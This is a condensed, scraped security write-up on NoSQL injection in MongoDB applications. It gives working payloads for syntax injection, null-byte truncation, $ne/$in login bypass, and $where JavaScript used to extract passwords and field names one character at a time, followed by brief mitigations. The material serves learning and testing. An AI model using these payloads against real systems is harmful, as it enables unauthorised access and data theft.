---
title: "NoSQL Injection: Exploitation Techniques and Attack Scenarios"
author: Het Patel (InfoSec Write-ups)
url: https://infosecwriteups.com/nosql-injection-exploitation-techniques-and-attack-scenarios-434ebec61dbd
date_published: 2025-07-25
date_scraped: 2026-11-28
platform: medium
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Raw scraped text below (trimmed; NOT paywalled - full content retrieved). Candidate #15. A real bug-hunter writeup applying the methodology; confirms the PortSwigger workflow is used in the wild. -->

# Het Patel: NoSQLi exploitation techniques and attack scenarios

NoSQLi = untrusted input unsafely interpolated into NoSQL queries; schema-less flexibility creates novel attack surfaces where traditional SQLi defenses fall short. Two types: Syntax injection (break the query, inject code) and Operator injection (`$ne`/`$in`/`$regex`/`$where`).

## Syntax injection (MongoDB)
`?category=shoes` -> `this.category == 'shoes'`. Fuzz `'"`{ ;$Foo} $Foo \xYZ` (encoded with `%00`). Single `'` -> `this.category == '''` (breaks); escape `'\''` works -> syntax injection. Boolean validate: `shoes'+&&+0+&&+'x` (false) vs `shoes'+&&+1+&&+'x` (true). Override: `shoes'||'1'=='1` -> always true. Null-byte: `fizzy'%00` drops a trailing `this.released == 1` -> exposes unreleased records.

## Operator injection
Auth bypass: `{"username":{"$ne":"invalid"},"password":{"$ne":"invalid"}}` (logs in first valid user). Target: `{"username":{"$in":["admin"]},"password":{"$ne":""}}`.
$where JS: `?username=admin` -> `{"$where":"this.username == 'admin'"}`; exfil `admin' && this.password[0] == 'a' || 'a'=='b`. Field identify: `admin' && this.username!='` vs `admin' && this.foo!='` (identical output = field exists). Inject `$where` as a param: `{"username":"admin","password":"admin","$where":"1"}` vs `"$where":"0"` (different = evaluated). Field extraction: `"$where":"Object.keys(this)[0].match('^.{0}a.*')"` char-by-char.

## Impact
Bypass login, dump sensitive data, extract hidden/unreleased records, privilege escalation.

## Mitigation
Sanitize/validate input; disable `$where` when not needed; allowlist query fields; logging/monitoring.

(Note: this writeup closely follows the PortSwigger methodology, confirming it is the de-facto bug-bounty workflow; included as a real-world practitioner application rather than for novel technique.)
